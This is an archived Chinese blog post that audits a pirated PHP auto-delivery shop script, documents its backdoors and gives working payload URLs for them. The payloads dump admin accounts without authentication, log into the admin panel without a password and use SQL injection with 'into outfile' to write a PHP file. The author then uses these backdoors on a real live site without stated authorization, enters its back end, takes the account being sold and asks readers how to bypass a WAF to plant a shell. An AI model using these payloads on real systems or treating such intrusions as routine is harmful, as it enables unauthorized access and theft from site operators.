---
title: 记一次由百度云会员引起的渗透 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/faka-hack
published_at: '2019-04-03'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- PHP
- SQL
- vip
summary: 前天找了点域渗透的环境和资料，都是百度云盘存储的，一个镜像十几个g，下不下来，发现网上有卖百度云VIP账号的，都是一些发卡网，刚好自己最近在学代码审计，就想着下载一套源码自己看看能不能审出漏洞。没想到还真看出来了点东西。
license: 版权归原作者所有
content_hash: sha256:4336c1987e3c4d6444133007ebdd79f72cc51c38001dd5a890bdd450e1dee392
---

> **原文标题**：记一次由百度云会员引起的渗透 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/faka-hack>
> **发布日期**：2019-04-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# 记一次由百度云会员引起的渗透

前天找了点域渗透的环境和资料，都是百度云盘存储的，一个镜像十几个g，下不下来，发现网上有卖百度云VIP账号的，都是一些发卡网，刚好自己最近在学代码审计，就想着下载一套源码自己看看能不能审出漏洞。没想到还真看出来了点东西。

Y4er2019年4月3日3 分钟阅读

[#PHP](/tags/PHP/)[#SQL](/tags/SQL/)[#vip](/tags/vip/)

文章目录

[前言](#前言)[开搞](#开搞)[[后门?]文件遍历](#后门文件遍历)[过滤方式](#过滤方式)[[后门]获取管理员账户](#后门获取管理员账户)[[后门]无需密码登录后台](#后门无需密码登录后台)[[后门]SQL注入](#后门sql注入)[后台任意文件上传](#后台任意文件上传)[漏洞利用](#漏洞利用)[实战](#实战)[总结](#总结)

百度云盘真的恶心，不开会员10k/s。

## 前言

前天找了点域渗透的环境和资料，都是百度云盘存储的，一个镜像十几个g，下不下来，发现网上有卖百度云VIP账号的，都是一些发卡网，刚好自己最近在学代码审计，就想着下载一套源码自己看看能不能审出漏洞。没想到还真看出来了点东西。

## 开搞

目标站点`xx.com`扫出了`readme.txt`，是**企业版PHP自动发卡源码免授权优化版**

![image.jpg](./images/01.webp)

看到这免授权优化版我就知道有戏，很可能存在后门。网上找了一套

![image.jpg](./images/02.webp)

目录结构和目标站点一样，应该就是这套了。

本地搭建，然后源代码扔到seay先跑着，我先大概看下架构

`index.php`入口

![image.jpg](./images/03.webp)

典型的mvc架构

![image.jpg](./images/04.webp)

伪静态重写URL

![image.jpg](./images/05.webp)

代码审计这方面我是新手，所以我的目标是找找sql注入、未授权访问、上传点以及越权，当然考虑到是免授权优化版，我还可以找找后门：文件遍历或者代码执行

## [后门?]文件遍历

`/bom.php`的`checkdir()`函数

![image.jpg](./images/06.webp)

![image.jpg](./images/07.jpg)

递归遍历当前目录下的所有文件。

这个文件应该是去除文件的bom头，不知道算不算后门。

## 过滤方式

`\includes\libs\Functions.php`

![image.jpg](./images/08.webp)

全局`makeSafe()`函数过滤，强转数字，`addslashes()`和`mysql_real_escape_string()`转义字符串，`strip_tags`去除html标签

`\includes\libs\Mysql.php`

MySQL使用UTF8编码

![image.jpg](./images/09.webp)

我发现的SQL语句变量全部使用单引号进行包裹，寄希望于seay，暂放。

## [后门]获取管理员账户

`\admin\adminInfo.php`没有鉴权

![image.jpg](./images/10.webp)

```php
function getmethod(){
	$ob = new Admin_Model();
	$items = $ob->getData(1, 10, "WHERE id <> -1");
	$index = 0;
	echo "<table border='1' style=''>";
	foreach($items as $item){
		echo "<tr>";
		$index ++;
		if($index == 1){
			foreach($item as $key => $val){
				if(preg_match("/^\d*$/",$key)){
					continue;
				}
				echo "<th>$key</th>";
			}
			echo "</tr>";
			echo "<tr>";
		}
		foreach($item as $key => $val){
			if(preg_match("/^\d*$/",$key)){
				continue;
			}
			echo "<td>$val</td>";
		}
		echo "</tr>";
	}
	echo "</table>";
}
```

payload：`/admin/adminInfo.php?action=get`

## [后门]无需密码登录后台

还是`\admin\adminInfo.php`

```php
function infomethod(){
	$ob = new Admin_Model();
	$u = $ob->getOneData($_GET['id']);
	$_SESSION['login_adminname']=$u['username'];
	$_SESSION['login_adminid']=$u['id'];
	$_SESSION['login_adminutype']=$u['utype'];
	$_SESSION['login_adminlimit']=explode('|',$u['adminlimit']);
}
```

payload:先访问`/admin/adminInfo.php?action=info&id=1`然后访问`/admin/`

## [后门]SQL注入

还是`\admin\adminInfo.php`的`infomethod()`函数

```php
$u = $ob->getOneData($_GET['id']);
```

id直接代入数据库查询，可尝试`into outfile`

payload

```
http://go.go/admin/admininfo.php?action=info&id=-1 union select 1,2,3,4,5,6,7,8,9,10,'<?php phpinfo()?>' into outfile 'E:/WWW/faka/1.php'
```

## 后台任意文件上传

`/admin/set.php`未对文件后缀校验

![image.jpg](./images/11.webp)

![image.jpg](./images/12.webp)

## 漏洞利用

文件遍历拿到后台=>`adminInfo.php`拿到管理员账户或直接登陆=>任意文件上传拿shell

## 实战

后门进入后台，上传没有写文件权限，sql注入outfile写文件被宝塔拦截，尝试多种方法无果，放弃，毕竟账号已经有了，下东西去。

![image.jpg](./images/13.webp)

ps:我没想到一个卖百度云账号的流水一天也能7k

## 总结

网站是死的，思路是活的。渗透测试的精髓是指哪打哪，希望我可以做到。**另外如果有师傅知道怎么绕过宝塔写shell的请pm我，感激不尽。**有在学代码审计的同学也欢迎找我交流哦！

[← 上一篇**代码执行/命令执行总结**](/posts/code-exec/)

[下一篇 →**如何禁止PHP脚本跨站跨目录**](/posts/php-anti-cross-site-dir/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2019年12月11日4 分钟阅读

## [Weiphp exp表达式注入](/posts/weiphp-exp-sql/)

在elseif语句中，如果传入的字段是数组，并且下标为0的值为exp，那么会执行 Db::raw()来进行表达式查询。

[#Weiphp](/tags/Weiphp/)[#PHP](/tags/PHP/)[#SQL](/tags/SQL/)

[→](/posts/weiphp-exp-sql/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月16日6 分钟阅读

## [Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE](/posts/trend-micro-mobile-security-rce/)

WFUser权限绕过+setcertificatesconfig文件上传+getWidgetPoolManager文件包含，很明显的组合拳。

[#CVE](/tags/CVE/)[#PHP](/tags/PHP/)[#getshell](/tags/getshell/)[#bypass](/tags/bypass/)[#upload](/tags/upload/)

[→](/posts/trend-micro-mobile-security-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年2月22日2 分钟阅读

## [CVE-2022-23131 Zabbix Web Frontend Bypassing the SAML SSO Authentication](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)

zabbix5.4的虚拟机 配置saml sso登录。文章进一步梳理环境搭建、漏洞分析、后利用等内容。

[#CVE](/tags/CVE/)[#zabbix](/tags/zabbix/)[#bypass](/tags/bypass/)[#PHP](/tags/PHP/)

[→](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)
